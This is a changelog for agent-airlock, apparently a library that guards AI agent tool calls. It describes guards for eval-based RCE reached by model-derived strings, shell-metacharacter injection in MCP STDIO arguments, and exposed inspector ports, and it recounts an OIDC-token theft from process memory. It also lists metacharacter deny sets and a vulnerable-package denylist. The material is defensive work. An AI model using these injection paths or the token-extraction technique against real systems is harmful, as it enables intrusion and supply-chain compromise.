- **`airlock corpus-bench` CLI.** New `python -m
  agent_airlock.cli.corpus_bench` runs the corpus through the
  guard chain and emits a report. Flags:

  ```
  --corpus-path PATH      # required
  --report {text,json,md} # default: text
  --baseline FLOAT        # override fixture baseline
  --threshold FLOAT       # override fixture threshold
  ```

  Exit codes: `0` gate pass, `1` generic error, `2` argparse usage,
  `3` gate FAILED (block rate regressed). structlog output is
  routed to stderr so stdout stays clean for machine parsing.

  Tests: 7 cases in `tests/cli/test_corpus_bench.py`.

### NOTE — Suggestion 3 deferred

The 2026-05-18 Product Improvements doc proposed an interop preset
for the Microsoft Agent Governance Toolkit (launched 2026-04-02).
The doc itself tagged the proposal `[major-needs-decision]` and
deferred the prompt. v0.8.2 does not include it — the strategic
question is logged at `ROADMAP_2026.md#post-v082-strategic-question-2026-05-18`
for resolution before any code lands.

### Surface additions (`__all__`)

- `CorpusEntry`, `CorpusPromptOutcome`
- `MetisInspiredCorpusBlockRateDecision`
- `MetisInspiredCorpusBlockRateGuard`
- `MetisInspiredCorpusBlockRateVerdict`
- `policy_presets.metis_inspired_corpus_block_rate_regression_defaults_2026_05_18`

### Carry-over (unchanged from v0.8.1)

- `OpenAPIDriftGuard` / `OpenAPIDriftDecision` / `OpenAPIDriftVerdict` / `vaccinate_openapi` (Hermes 2026-05-13 paper anchor)
- `mcp_calc_server_bundle_defaults_2026_05_15` composition factory
- v0.8.0 surfaces: `EvalRCEGuard`, `InspectorExposureGuard`, `AgentSDKCreditBudget`

---

## [0.8.1] - 2026-05-17 — "OpenAPI Drift Guard (Hermes 2026-05-13 paper) + MCP Calc-Server bundle preset"

Sunday-evening cut on top of v0.8.0. **Minor bump** — one new public
primitive (`OpenAPIDriftGuard`), one composition factory for the
existing CVE-2026-44717 surface. No breaking changes.

### ADD

- **OpenAPI Drift Guard (Hermes paper anchor).** The Hermes paper
  ([arXiv:2605.14312](https://arxiv.org/abs/2605.14312), 2026-05-13)
  measured production OpenAPI-driven agent failures and found that
  the dominant failure mode is **payload-shape drift**: missing
  required fields, invented fields, type mismatches. The agent
  emits a request body that violates the published schema; the
  downstream service either rejects it (retry loop) or, worse,
  dispatches on the malformed payload.

  v0.8.1 ships `agent_airlock.mcp_spec.openapi_drift_guard.OpenAPIDriftGuard`
  as the runtime gate one layer above the v0.7.x / v0.8.0 exploit-shape
  guards. Three drift modes:

  | Mode | Behaviour on drift |
  |---|---|
  | `strict` (default) | `allowed=False`, verdict `DENY_DRIFT` |
  | `warn` | `allowed=True`, verdict `ALLOW_WARN`, structured log |
  | `shadow` | `allowed=True`, verdict `ALLOW_SHADOW`, no log |

  Per the 2026-05-17 operator decision, the caller supplies the
  spec as a parsed dict — agent-airlock does not import PyYAML or
  any spec-loader. Three divergence categories detected:
  `missing_required`, `unknown_field` (when `additionalProperties:
  false`), `type_mismatch` (incl. Python `bool` not accepted as
  JSON `integer`).

  Companion `vaccinate_openapi(spec, drift_mode=...)` decorator
  factory wraps a tool function and raises `OpenAPIDriftViolation`
  on a deny decision.

  Decision dataclass mirrors the v0.7.x / v0.8.0 family —
  `allowed: bool` for chain-friendly composition.

  Factory: `policy_presets.openapi_doc_drift_guard_defaults(spec,
  drift_mode="strict")`.

  Doc: `docs/policies/openapi-drift-guard.md`.

- **MCP Calc-Server bundle preset (CVE-2026-44717 composition).**
  `policy_presets.mcp_calc_server_bundle_defaults_2026_05_15()` is
  a **composition factory** that wires v0.8.0's `EvalRCEGuard` and
  v0.7.6's `StdioCommandInjectionGuard` under a single preset_id
  namespace (`mcp_calc_server_bundle_2026_05_15`) scoped to a
  curated calc-server tool-name pattern set (`calc`, `calculate`,
  `evaluate`, `sympy_eval`, `math_eval`).

  **Honest scope:** this preset does NOT introduce a new runtime
  detector. The eval-sink and shell-metachar detection ship in
  v0.8.0 / v0.7.6. The bundle gives security teams cataloguing
  CVE-2026-44717 coverage one row to point to and a `composes`
  field naming both underlying guards.

  Operators wanting bare-eval detection on every tool regardless
  of name should keep using
  `stdio_guard_eval_defaults_2026_05_15()` directly. The bundle
  is the per-tool-class projection.

### Tests

- `tests/mcp_spec/test_openapi_drift_guard.py` — 21 cases covering
  clean payload, missing required, unknown field, type mismatch
  (including bool-vs-integer), unknown operation, drift modes,
  construction validation, decision-shape invariants, and
  `vaccinate_openapi` round-trips.
- `tests/test_mcp_calc_server_bundle_preset.py` — 12 cases covering
  factory shape, `composes` field enumeration, override
  propagation, and construction validation.

### Surface additions (`__all__`)

- `OpenAPIDivergence`
- `OpenAPIDivergenceKind`
- `OpenAPIDriftDecision`
- `OpenAPIDriftGuard`
- `OpenAPIDriftVerdict`
- `OpenAPIDriftViolation`
- `vaccinate_openapi`
- `policy_presets.openapi_doc_drift_guard_defaults`
- `policy_presets.mcp_calc_server_bundle_defaults_2026_05_15`

### Carry-over (unchanged from v0.8.0)

- `EvalRCEGuard` / `EvalRCEDecision` / `EvalRCEVerdict` (CVE-2026-44717)
- `InspectorExposureGuard` / `InspectorExposureDecision` / `InspectorExposureVerdict` (CVE-2026-23744 runtime)
- `AgentSDKCreditBudget` / `AgentSDKCreditDecision` / `AgentSDKCreditVerdict` (Anthropic 2026-06-15 billing split)

---

## [0.8.0] - 2026-05-17 — "Eval-RCE (CVE-2026-44717) + MCP Inspector runtime scan (CVE-2026-23744) + Agent SDK Credit pool budget"

Sunday cut. **Minor bump** — three additive ADD rows, two CVE-anchored
guards plus a new public budget primitive. No breaking changes.

### ADD

- **Eval-RCE guard (CVE-2026-44717).** NVD 2026-05-15: MCP Calculate
  Server < 0.1.1 used `eval()` to evaluate user math expressions
  without input sanitization (RCE; patched in 0.1.1 by pinning
  `local_dict`). The exploit class is **not MCP-Calculate-specific** —
  any tool reaching `eval()` / `exec()` / `compile()` /
  `__import__()` / `getattr()` / `sympy.parsing.sympy_parser.parse_expr()`
  with a model-derived string is vulnerable. New module
  `src/agent_airlock/mcp_spec/eval_rce_guard.py` ships
  `EvalRCEGuard.evaluate(args) -> EvalRCEDecision`. Detects bare-eval
  invocations on any string-valued field (word-boundary regex avoids
  false-positives on substrings like `'Eval Industries'`). Includes a
  curated vulnerable-package denylist (`mcp-calculate-server`
  `0.0.8`/`0.0.9`/`0.1.0`) and a `parse_expr` safe-form exemption
  (`local_dict=` / `global_dict=` pinning is the upstream patch).
  Companion factory:
  `policy_presets.stdio_guard_eval_defaults_2026_05_15()`. Tests:
  `tests/mcp_spec/test_eval_rce_guard.py` (21 cases). Doc:
  `docs/policies/eval-rce-cve-2026-44717.md`. Complementary to v0.7.5
  `FilterEvalRCEGuard` (lambda / Expression.Lambda syntax shapes).

- **MCP Inspector exposure guard (CVE-2026-23744 runtime extension).**
  v0.5.x ships `bind_address_guard.py` for the config-time check
  (operator-supplied bind address is `0.0.0.0`); this is the runtime
  complement that scans the process's actual LISTEN sockets via
  stdlib `/proc/net/tcp`. New module
  `src/agent_airlock/mcp_spec/inspector_exposure_guard.py` ships
  `InspectorExposureGuard.scan_listeners() -> InspectorExposureDecision`.
  Detects IPv4 `0.0.0.0` binds on the MCPJam inspector port range
  (6274–6277). Operator opt-out via `MCP_INSPECTOR_REQUIRE_AUTH=1`.
  **Linux-only** — fails-open on macOS / Windows with a dedicated
  `UNKNOWN_PLATFORM_UNSUPPORTED` verdict so CI matrix runs on
  non-Linux don't red-flag a Linux-only path. Companion factory:
  `policy_presets.mcp_inspector_exposure_guard_defaults()`. Tests:
  `tests/mcp_spec/test_inspector_exposure_guard.py` (11 cases, all
  using stdlib `/proc/net/tcp` fixture files — no live socket
  dependency). Doc:
  `docs/policies/mcp-inspector-exposure-guard.md`.

- **Agent SDK Credit pool budget primitive.** Anthropic's 2026-06-15
  billing split (Zed blog 2026-05-14) decouples Claude subscriptions
  from Claude Code usage when routed through tools like Zed / Agent
  SDK, with per-month credit pools ($20 Pro / $100 Max 5x / $200
  Max 20x). New module `src/agent_airlock/budget/agent_sdk_credit.py`
  ships `AgentSDKCreditBudget(monthly_credit_usd, tier_label=None)`
  with `register_call(model, input_tokens, output_tokens) ->
  AgentSDKCreditDecision`. 90% `NEAR_LIMIT` (still
  `allowed=True` — operator policy may convert), 100% `EXHAUSTED`
  (`allowed=False`). Packaged pricing table
  `data/anthropic_pricing_2026_06.json` covers Opus 4.6/4.7,
  Sonnet 4.6, Haiku 4.5. Unknown models fail-closed
  (`ValueError`). Tests:
  `tests/budget/test_agent_sdk_credit.py` (11 cases). Doc:
  `docs/budget/agent-sdk-credit.md`.

### Public-surface additions (semver-minor — new namespace + new symbols)

```python
from agent_airlock import (
    # Eval-RCE (CVE-2026-44717)
    DEFAULT_EVAL_SINKS, DEFAULT_VULNERABLE_PACKAGES,
    EvalRCEDecision, EvalRCEGuard, EvalRCEVerdict,
    # MCP Inspector exposure (CVE-2026-23744 runtime)
    DEFAULT_INSPECTOR_PORTS,
    InspectorExposureDecision, InspectorExposureGuard, InspectorExposureVerdict,
    # Agent SDK Credit pool budget
    AGENT_SDK_TIER_USD,
    AgentSDKCreditBudget, AgentSDKCreditDecision, AgentSDKCreditVerdict,
    load_anthropic_pricing_2026_06,
)
from agent_airlock.policy_presets import (
    stdio_guard_eval_defaults_2026_05_15,
    mcp_inspector_exposure_guard_defaults,
)
```

### Tests + coverage

- 21 new cases for `EvalRCEGuard`
- 11 new cases for `InspectorExposureGuard`
- 11 new cases for `AgentSDKCreditBudget`
- Net: **2,329 → 2,372** tests (+43); coverage above the 82% CI floor.

### TDD

Strict red-green-refactor for all three: 43 tests written first,
watched fail with `ModuleNotFoundError`, then minimal implementations,
then watched all 43 pass.

### Honest scope

- All three guards are heuristic / data-driven (regex shapes,
  curated denylists, runtime listener scans). They catch the
  disclosed CVE classes and obvious obfuscation variants, but they
  are **not** complete static analyzers.
- `EvalRCEGuard` vulnerable-package denylist is curated. Operators
  keep it current as new CVEs in the class drop.
- `InspectorExposureGuard` is Linux-only (stdlib `/proc/net/tcp`).
  Non-Linux platforms fail-open. Operators on macOS / Windows who
  want a runtime check should layer their own psutil-based scan.
- `AgentSDKCreditBudget` is in-process only. Cross-process /
  cross-restart persistence is out of scope; operators layer their
  own sink (Redis / file / DB) if needed.
- The 2026-06 pricing table is a snapshot. Operators on enterprise
  / annual contracts override via the `override_pricing=` kwarg.
- The 0.2.x Claude Agent SDK forward bump (Opus 4.7 ≥0.2.111)
  still carries — separate Sunday-review candidate.

### Primary sources

- https://nvd.nist.gov/vuln/detail/CVE-2026-44717 (2026-05-15)
- https://github.com/boroeurnprach/CVE-2026-23744-PoC
- https://zed.dev/blog/anthropic-subscription-changes (2026-05-14)

---

## [0.7.6] - 2026-05-12 — "OIDC publish-window guard (TanStack 2026-05-11) + MCP STDIO command-injection guard (Snyk ToxicSkills 2026-05-05)"

Tuesday daily cut. Minor bump — two ADD rows, both structurally pure
(no SDK imports). **No breaking changes.** Operator-parallel to a
mannsetu DAY 6 SEV-1 hotfix; both guards are regex/string-set match
over tool-call args.

### ADD

- **OIDC publish-window guard (TanStack postmortem 2026-05-11).**
  An attacker extracted the GitHub Actions runner's OIDC token from
  `/proc/<pid>/maps` and `/proc/<pid>/mem` of the Runner.Worker
  process and used it to republish 42 packages × 84 versions
  outside the workflow's own publish step. The npm trusted-publisher
  binding has no per-publish review — once configured, any code path
  in the workflow can mint a publish-capable token. New module
  `src/agent_airlock/mcp_spec/oidc_publish_window_guard.py` ships
  `OIDCPublishWindowGuard.evaluate(args) -> OIDCPublishWindowDecision`.
  Detects: `(package, version)` arg pair on the operator-supplied
  blast list, OR npm-registry tarball URLs
  (`https://registry.npmjs.org/<pkg>/-/...-<ver>.tgz`) targeting any
  pair. Ships with a curated 2026-05-11 fixture
  (`data/oidc_publish_blast_2026_05_11.json`, 89 entries: 84 TanStack
  npm packages + 5 cross-ecosystem entries per Aikido 2026-05-11)
  loadable via `load_blast_list_from_2026_05_11()`. Companion factory
  `policy_presets.npm_oidc_publish_window_guard_defaults()` returns
  the recommended config dict — parity with v0.7.5's
  `semantic_kernel_filter_eval_rce_2026_25592_26030_defaults`. 13
  regression tests. Doc:
  `docs/policies/npm-oidc-publish-window-guard.md`.

- **MCP STDIO command-injection guard (carried from 2026-05-11
  prompt).** Snyk ToxicSkills disclosed via Help Net Security
  2026-05-05: "1 in 4 MCP servers opens AI agent security to code
  execution risk." MCP STDIO transport accepts an argv vector that
  often arrives via the model's tool-call payload — a shell metachar
  opens an injection path. New module
  `src/agent_airlock/mcp_spec/stdio_command_injection_guard.py`
  ships `StdioCommandInjectionGuard.evaluate(args) ->
  StdioCommandInjectionDecision`. Denies on default shell metachar
  set (`;`, `&&`, `||`, `|`, newline, CR, backtick, `$(`) in any
  argv element. **Opt-in** path-traversal check via
  `cwd_allowlist=(...)` — empty allowlist (default) disables it so
  operators who don't route through a fixed cwd see no false
  positives. Operators can extend the metachar set via
  `extra_metachars`. Companion factory
  `policy_presets.mcp_stdio_command_injection_preset_defaults()`.
  18 regression tests (incl. 7 parametrised metachar variants +
  inside/outside-allowlist + extension). Doc:
  `docs/policies/mcp-stdio-command-injection-guard.md`.

### Public-surface additions (semver-minor — additive new symbols)

```python
from agent_airlock import (
    # OIDC publish-window (TanStack 2026-05-11)
    OIDCPublishWindowDecision,
    OIDCPublishWindowGuard,
    OIDCPublishWindowVerdict,
    load_blast_list_from_2026_05_11,
    # MCP STDIO command-injection (HelpNetSecurity 2026-05-05)
    DEFAULT_SHELL_METACHARS,
    StdioCommandInjectionDecision,
    StdioCommandInjectionGuard,
    StdioCommandInjectionVerdict,
)
from agent_airlock.policy_presets import (
    npm_oidc_publish_window_guard_defaults,
    mcp_stdio_command_injection_preset_defaults,
)
```

### Tests

- 13 new cases in `tests/mcp_spec/test_oidc_publish_window_guard.py`
- 18 new cases in `tests/mcp_spec/test_stdio_command_injection_guard.py`
- Net: **2,298 → 2,329** tests; coverage above the 82% CI floor.

### TDD

Strict red-green-refactor for both ADDs: tests written first, watched
fail with `ModuleNotFoundError`, then minimal implementations, then
watched all pass. No production code without a failing test first.

### Honest scope

- The OIDC blast-list guard is a **known-bad denier**, not a generic
  OIDC anomaly detector. Architectural fix is npm's per-publish-
  review (postmortem "Remediation Guidance"); the runtime side is
  this guard.
- The 2026-05-11 fixture is a point-in-time snapshot. Operators
  regenerate the JSON when new blast-list extensions are confirmed.
  Sunday weekly-review surfaces this as a checklist item.
- The STDIO traversal check is opt-in (empty `cwd_allowlist`
  disables it) so operators who don't route through a fixed cwd see
  no false positives.
- 0.2.x Claude Agent SDK forward bump (Opus 4.7 ≥0.2.111) still NOT
  in scope — carries to next Sunday's weekly review per v0.7.3's
  "Honest scope".

### Primary sources

- https://tanstack.com/blog/npm-supply-chain-compromise-postmortem (2026-05-11) — ADD-1 anchor
- https://www.aikido.dev/blog/mini-shai-hulud-is-back-tanstack-compromised (2026-05-11) — ADD-1 cross-ecosystem
- https://www.helpnetsecurity.com/2026/05/05/ai-agent-security-skills-blind-spots/ (2026-05-05) — ADD-2 anchor

---

## [0.7.5] - 2026-05-10 — "Filter-Eval RCE guard (CVE-2026-25592 + CVE-2026-26030)"

Sunday daily cut. Minor bump — single ADD row introducing four new
public surfaces. **No breaking changes.** Operator-parallel to a
LIFE-SAFETY DAY 4 SEV-1 hotfix on a sibling repo (mannsetu); ADD-1 is
structurally pure (regex-only, no SDK import, no shared registrar
admin path).

### ADD

- **Filter-Eval RCE guard.** Microsoft's 2026-05-07 MSRC blog
  ["When prompts become shells: RCE vulnerabilities in AI agent frameworks"][msrc]
  disclosed two CVEs in the Semantic Kernel filter-evaluation
  pipeline: **CVE-2026-25592** (Python lambda-filter eval RCE) and
  **CVE-2026-26030** (C# template-expression eval RCE). The exploit
  class is **not Semantic-Kernel-specific** — any agent framework
  that compiles user-controlled filter expressions is vulnerable.
  New module `src/agent_airlock/mcp_spec/filter_eval_rce_guard.py`
  ships `FilterEvalRCEGuard.evaluate(args)` returning a frozen
  `FilterEvalRCEDecision` with `allowed: bool` (mirrors
  `AllowlistVerdict` and `OutcomesRubricDecision` for chain-friendly
  composition). Detection is regex-based on a default vocabulary of
  suspect fields (`filter`, `condition`, `predicate`, `template`,
  `expression`, `where`, `lambda`) — operators on a non-default
  vocabulary can override; the most defensive mode is
  `scan_all_fields=True`. The guard is a **syntax-shape detector**:
  it catches the disclosed CVE payload class and the obvious
  obfuscation variants (multi-line, leading whitespace) without
  evaluating the expression itself. No `semantic-kernel` dep.
  Companion preset:
  `policy_presets.semantic_kernel_filter_eval_rce_2026_25592_26030_defaults()`
  returns the recommended config dict — parity with
  `mcp_config_path_traversal_cve_2026_31402`. Tests:
  `tests/mcp_spec/test_filter_eval_rce_guard.py` (19 cases). Doc:
  `docs/policies/semantic-kernel-filter-eval-rce.md`.

[msrc]: https://www.microsoft.com/en-us/security/blog/2026/05/07/prompts-become-shells-rce-vulnerabilities-ai-agent-frameworks/

### Public-surface additions (semver-minor — additive new symbols)

```python
from agent_airlock import (
    FILTER_EVAL_RCE_DEFAULT_SUSPECT_FIELDS,
    FilterEvalRCEDecision,
    FilterEvalRCEGuard,
    FilterEvalRCEVerdict,
)
from agent_airlock.policy_presets import (
    semantic_kernel_filter_eval_rce_2026_25592_26030_defaults,
)
```

### Tests

- 19 new cases in `tests/mcp_spec/test_filter_eval_rce_guard.py`:
  - CVE-2026-25592 Python lambda in `filter` field
  - lambda in `condition` field
  - CVE-2026-26030 C# `Expression.Lambda<>` in `template`
  - Mustache-style template-eval token
  - benign equality filter NOT denied (no false positives)
  - benign field with the substring "Lambda" in a string value NOT denied
  - missing filter fields / `None` args → ALLOW
  - multi-line lambda injection denied
  - leading-whitespace lambda denied
  - `scan_all_fields=True` catches lambdas in unknown fields
  - default mode preserves the suspect-field allowlist
  - custom suspect-fields (positive + negative)
  - construction-time rejection (non-frozenset, non-string member)
  - factory shape, `scan_all_fields` override, `suspect_fields` override
- Net: **2,279 → 2,298** tests; coverage stays above the 82% CI floor.

### Honest scope

- The guard is a regex heuristic. It catches the disclosed CVE
  payload class and the obvious obfuscation variants. A determined
  attacker who controls the field name can hide the lambda outside
  the default vocabulary — `scan_all_fields=True` is the
  operator-defensive remedy.
- The full Semantic Kernel adapter trio (lib + tests + docs) is
  scoped as an M-effort future-day row, not today. Today's ship is
  the policy preset; the adapter trio is the follow-up.
- The 0.2.x Claude Agent SDK forward bump (Opus 4.7 ≥0.2.111)
  carries to next Sunday's weekly review per v0.7.3's "Honest
  scope" — still NOT in scope here.

---

## [0.7.4] - 2026-05-09 — "Managed Agents Outcomes-rubric guard (2026-05-06 anchor)"

Saturday daily cut. Minor bump — single ADD row introducing four new
public surfaces. **No breaking changes.** Operator-parallel to a
LIFE-SAFETY DAY 3 SEV-1 hotfix on a sibling repo (mannsetu); ADD-1 is
structurally pure (no SDK import, no shared registrar admin path).

### ADD

- **Managed Agents Outcomes-rubric guard.** Anthropic's 2026-05-06 SF
  Code event shipped Managed Agents with a structured **Outcomes**
  rubric (beta) — a rubric run produces a verdict identifier that
  downstream tool calls should carry as a provenance anchor. New
  module `src/agent_airlock/integrations/managed_agents_outcomes_guard.py`
  ships `ManagedAgentsOutcomesGuard.evaluate(provenance)` returning a
  frozen `OutcomesRubricDecision` with `allowed: bool` (mirrors
  `AllowlistVerdict` for chain-friendly composition). Default
  `allowlist=frozenset()` denies all calls — operators must explicitly
  enrol the rubric IDs they trust. The provenance field name is
  operator-overridable. The guard is **not** an Anthropic SDK
  consumer — frozenset[str] lookup, no install cost.
  Companion preset: `policy_presets.managed_agents_outcomes_2026_05_06_defaults()`
  returns the recommended config dict. Tests:
  `tests/integrations/test_managed_agents_outcomes_guard.py` (15 cases incl.
  custom-field override + composability proof + bad-allowlist
  construction-time rejection). Doc:
  `docs/policies/managed-agents-outcomes-2026-05-06.md`.
  Primary sources:
    - https://platform.claude.com/docs/en/managed-agents/dreams (2026-05-06)
    - https://code.claude.com/docs/en/routines (2026-05-06)

### Public-surface additions (semver-minor — additive new symbols)

```python
from agent_airlock import (
    MANAGED_AGENTS_OUTCOMES_2026_05_06_DEFAULT_FIELD,
    ManagedAgentsOutcomesGuard,
    OutcomesRubricDecision,
    OutcomesRubricVerdict,
)
from agent_airlock.policy_presets import managed_agents_outcomes_2026_05_06_defaults
```

### Tests

- 15 new cases in `tests/integrations/test_managed_agents_outcomes_guard.py`:
  deny-all default; allowlisted permit; mismatched rubric deny; absent
  provenance / absent key / empty-string ID / non-string ID; custom
  field name (positive + negative); composability with
  `manifest_only_allowlist.AllowlistVerdict`; bad-allowlist
  construction rejection (non-frozenset, non-string member); preset
  factory shape, default empty allowlist, provenance-field override.
- Net: **2,264 → 2,279** tests; coverage stays above the 82% CI floor.

### Honest scope

- Anthropic's Managed Agents and Outcomes are **beta**. The rubric
  ID format and the field name carrying the anchor in tool-call
  payloads may shift between today (2026-05-06 anchor) and Q3 2026
  GA. The allowlist is a frozenset of strings (no regex), and the
  field name is operator-overridable.
- **Dreaming** memory-curation payloads (the 2026-05-06 research
  preview) are out-of-scope for this guard. Sunday 2026-05-10
  weekly-review candidate for a separate preset.
- The 0.2.x Claude Agent SDK forward bump (Opus 4.7 requires Agent
  SDK ≥0.2.111) carries to Sunday's weekly review per v0.7.3's
  explicit "Honest scope" — still NOT in scope here.

---

## [0.7.3] - 2026-05-06 — "Claude Agent SDK floor bump 0.1.58 → 0.1.73 + PostToolUse duration_ms hook regression"

Wednesday daily cut. Patch bump — single UPDATE row. Closes the
2-day operator-flagged TODO inside `anthropic_claude_agent_sdk.py`
("Update this tuple when a new version has been verified") and
forwards the SDK 0.1.73 `duration_ms` PostToolUse hook field into
the audit-receipt body.

### UPDATE

- **Claude Agent SDK supported-version tuple bumped 0.1.58 → 0.1.58, 0.1.73.**
  `SUPPORTED_SDK_VERSIONS` now lists both pins; the floor stays at
  0.1.58 for backward compatibility with the v0.6.1-shipped trio.
  `[claude-agent]` extra cap widened from `>=0.1.58` to
  `>=0.1.58,<0.2.0` — the 0.2.x line (Opus 4.7 requires Agent SDK
  >=0.2.111) is intentionally out of scope for this floor and is a
  separate forward-bump candidate.

- **`posttooluse_audit_payload(hook_input)` helper.** New function
  that maps a Claude Agent SDK PostToolUse hook input to an Airlock
  audit-receipt body. SDK v0.1.73 (released 2026-05-04) added
  `duration_ms` (tool execution time, excluding permission prompts
  and PreToolUse hooks); the helper forwards the field when present
  and remains backward-compatible with 0.1.58 payloads where it's
  absent. The body carries an explicit
  `sdk_field_durations_present` boolean so downstream observability
  can distinguish "0.1.58 payload" from "0.1.73 payload that
  happened to be 0ms".

### Tests

- 3 new regression cases in
  `tests/integrations/test_anthropic_claude_agent_sdk.py`:
  - `duration_ms` propagates when SDK supplies it (0.1.73+ payload)
  - `duration_ms` omitted for older 0.1.58 payloads (no synthesis)
  - 0ms duration is preserved distinctly from absent
    (regression against future conflation bugs)
- Existing `test_pyproject_pins_extra_at_minimum_version` updated
  to assert the new `>=0.1.58,<0.2.0` cap.

### Public-surface additions (semver-patch — additive)

```python
from agent_airlock.integrations.anthropic_claude_agent_sdk import (
    posttooluse_audit_payload,  # NEW
)
```

No top-level re-export — the helper is opt-in at the integrations
namespace, mirroring how `memory_helpers()` already lives.

### Honest scope

- The 0.2.x SDK line is **not** in scope today. Operators wanting
  Opus 4.7 hosted-Claude-Code support will need a separate forward
  bump (Sunday 2026-05-10 review candidate).
- No README claim regression bump (UPDATE-1 doesn't move the 11+2
  adapter/example split).

### Primary sources

- https://pypi.org/project/claude-agent-sdk/ — v0.1.73 (2026-05-04)
- https://releasebot.io/updates/anthropic — Anthropic May 2026
  release notes ("PostToolUse and PostToolUseFailure hook inputs
  now include `duration_ms`")

---

## [0.7.2] - 2026-05-05 — "CrewAI canonical-leg trio (closes #5)"

Tuesday daily cut. Patch bump — single additive ADD row. Closes the
longest-open backlog issue (#5, opened 2026-03-14) by promoting
CrewAI from example-only to adapter-shipped (11th adapter). Same
playbook that landed PydanticAI yesterday.

### ADD

- **CrewAI canonical-leg trio** (closes [#5](https://github.com/sattyamjjain/agent-airlock/issues/5)) —
  promotes the previously example-only CrewAI integration to
  adapter-shipped. New module
  `src/agent_airlock/integrations/crewai.py` ships
  `CrewAIAdapter.wrap_crew(crew, *, policy=...)` that walks
  `crew.agents` → `agent.tools` and replaces each tool's `_run` (or
  `func` for `@tool`-decorated callables) with the Airlock-decorated
  version; also walks `crew.tasks` for task-level
  `Task(tools=[...])` overrides. `wrap_agent(agent, policy=...)` is
  exposed for the standalone-researcher pattern. Optional dep behind
  `[crewai]` extra (`crewai>=1.14.4,<2.0`). v1.14.4 is the floor
  because that's the release that introduced native MCP server
  support — older versions wire MCP through a different surface and
  would silently mis-wire. New top-level re-exports: `CrewAIAdapter`,
  `CrewAIMissingError`. The `crewai` package is **not** imported at
  module load — callers without the extra still `import
  agent_airlock` cleanly. Tests:
  `tests/integrations/test_crewai_adapter.py` (8 cases incl.
  task-level override walk + version-drift `UserWarning` regression).
  Doc: `docs/integrations/crewai.md`. Primary source —
  https://github.com/crewAIInc/crewAI/releases/tag/1.14.4

### Tests + coverage

- 8 new tests for the CrewAI adapter
- 1 new test in `tests/test_readme_framework_claims.py` for the
  CrewAI promotion regression (11 + 2 split)
- README claim regression count constants bumped from `10 + 3` to
  `11 + 2`

### Public-surface additions (semver-patch — additive)

```python
from agent_airlock import CrewAIAdapter, CrewAIMissingError
```

### Honest scope

- `crewai` is heavy (pulls `litellm`, `chromadb`, `embedchain`); kept
  strictly opt-in via `[crewai]` extra.
- The v1.14.5a1 / a2 alpha cycle is supported but not the floor —
  operators on the alpha track should pin manually.
- `tests/test_readme_framework_claims.py` count constants now lock
  the 11+2 split. Will fail loudly on any future drift.

---

## [0.7.1] - 2026-05-04 — "PydanticAI canonical leg + parse_lock re-export + 3.13 CI required"

Monday daily cut. Patch bump — three additive rows. v0.7.0's explicit
carry-forward (`parse_lock` re-export gap) is closed; PydanticAI is
promoted from example-only to adapter-shipped (10th adapter); the 3.13
CI matrix row is promoted from best-effort to required after two clean
release cycles.

### ADD

- **PydanticAI canonical-leg trio** (issue ADD-1, 2026-05-04 prompt) —
  promotes the previously example-only PydanticAI integration to
  adapter-shipped. New module
  `src/agent_airlock/integrations/pydantic_ai.py` ships
  `PydanticAIAdapter.wrap_agent(agent, *, policy=...)` that walks
  `agent.toolsets`, replaces each function-tool's callable with the
  Airlock-decorated version, and (when `attach_output_validate=True`,
  the default) wires the v1.88.0+ `output_validate` hook to the
  existing `agent_airlock.sanitizer`. Optional dep behind
  `[pydantic-ai]` extra (`pydantic-ai>=1.88.0,<2.0`). New top-level
  re-exports: `PydanticAIAdapter`, `PydanticAIMissingError`. The
  `pydantic-ai` package is **not** imported at module load — callers
  without the extra still `import agent_airlock` cleanly. Tests:
  `tests/integrations/test_pydantic_ai_adapter.py` (7 cases incl.
  version-drift `UserWarning` regression). Doc:
  `docs/integrations/pydantic-ai.md`. Primary source —
  https://github.com/pydantic/pydantic-ai/releases/tag/v1.89.1

### UPDATE

- **`parse_lock` top-level re-export** (carry-forward from v0.6.0/v0.6.1/v0.7.0).
  `parse_lock` plus `LockEntry`, `LockfileDriftError`, `LockfileFormatError`,
  `PolicyBundleLock`, `build_lock`, `read_lock`, `write_lock` are now reachable
  directly from the top-level package. Closes the explicit "honest
  scope" caveat that carried across three releases.
  Tests: `tests/test_parse_lock_export.py` (6 cases incl.
  write→parse and render→parse round-trips). Primary source —
  https://github.com/sattyamjjain/agent-airlock/releases/tag/v0.7.0

- **3.13 CI matrix row promoted to required.** v0.6.1 + v0.7.0 both
  shipped with `continue-on-error: true` for 3.13. Two clean cycles
  is the original promotion criterion; the row is now a hard-fail.
  No platform-wheel gaps surfaced in the past two cycles.

### Tests + coverage

- 7 new tests for the PydanticAI adapter
- 6 new tests for the `parse_lock` re-export gap closure
- 1 new test in `tests/test_readme_framework_claims.py` for the
  PydanticAI promotion regression (10 + 3 split)
- Net: **2,236 → 2,250** tests; coverage above the 82% CI floor

### Public-surface additions (semver-patch since all are additive)

```python
from agent_airlock import (
    # v0.7.1 — PydanticAI adapter
    PydanticAIAdapter, PydanticAIMissingError,
    # v0.7.1 — pack/lock primitives at top level
    LockEntry, LockfileDriftError, LockfileFormatError,
    PolicyBundleLock, build_lock, parse_lock, read_lock, write_lock,
)
```

### Honest scope

- The `pydantic-ai` package is heavy (pulls `pydantic-graph`, `mcp`,
  `eval-type-backport`); kept strictly opt-in.
- README adapter/example split is now **10 adapter-shipped + 3
  example-only** (v0.6.1 was 9 + 4). The README claim regression
  test fails the build if either side drifts.

---

## [0.7.0] - 2026-05-03 — "Backlog triage cut: Docker hardening + Redis distributed rate-limit + ed25519 signed identity"

Sunday afternoon cut after the 2026-05-03 backlog triage. Three issues
cleared, one minor bump because Issue #33 introduces new public
surfaces (`SignedAgentIdentity`, `sign_identity`, `verify_identity`,
`pubkey_fingerprint`, `IdentityVerificationError`).

**No breaking changes.** Every new flag and module is opt-in. Existing
callers see identical behaviour.

### Closed issues

- **#37 — DockerBackend rootless-required mode**

  `DockerBackend(require_rootless=True)`: `is_available()` now
  inspects `docker info`'s `SecurityOptions` and reports unavailable
  unless the daemon advertises `rootless` or `name=rootless`. Closes
  the multi-tenant-CI threat model where the daemon silently ran as
  root.

- **#38 — DockerBackend image-digest-pin enforcement**

  `DockerBackend(require_digest_pin=True)`: construction-time regex
  check refuses tag-only images. Accepts only `<name>@sha256:<64-hex>`.
  Closes the floating-tag supply-chain risk where a tag's identity
  could change under you. Both flags also documented in
  [`docs/sandbox/docker.md`](docs/sandbox/docker.md).

- **#1 — Redis-backed distributed rate limiter**

  New `agent_airlock.redis_rate_limit.RedisRateLimit` subclass of
  `policy.RateLimit`. Drop-in replacement that shares token-bucket
  state across processes via a Redis hash + Lua script. Closes the
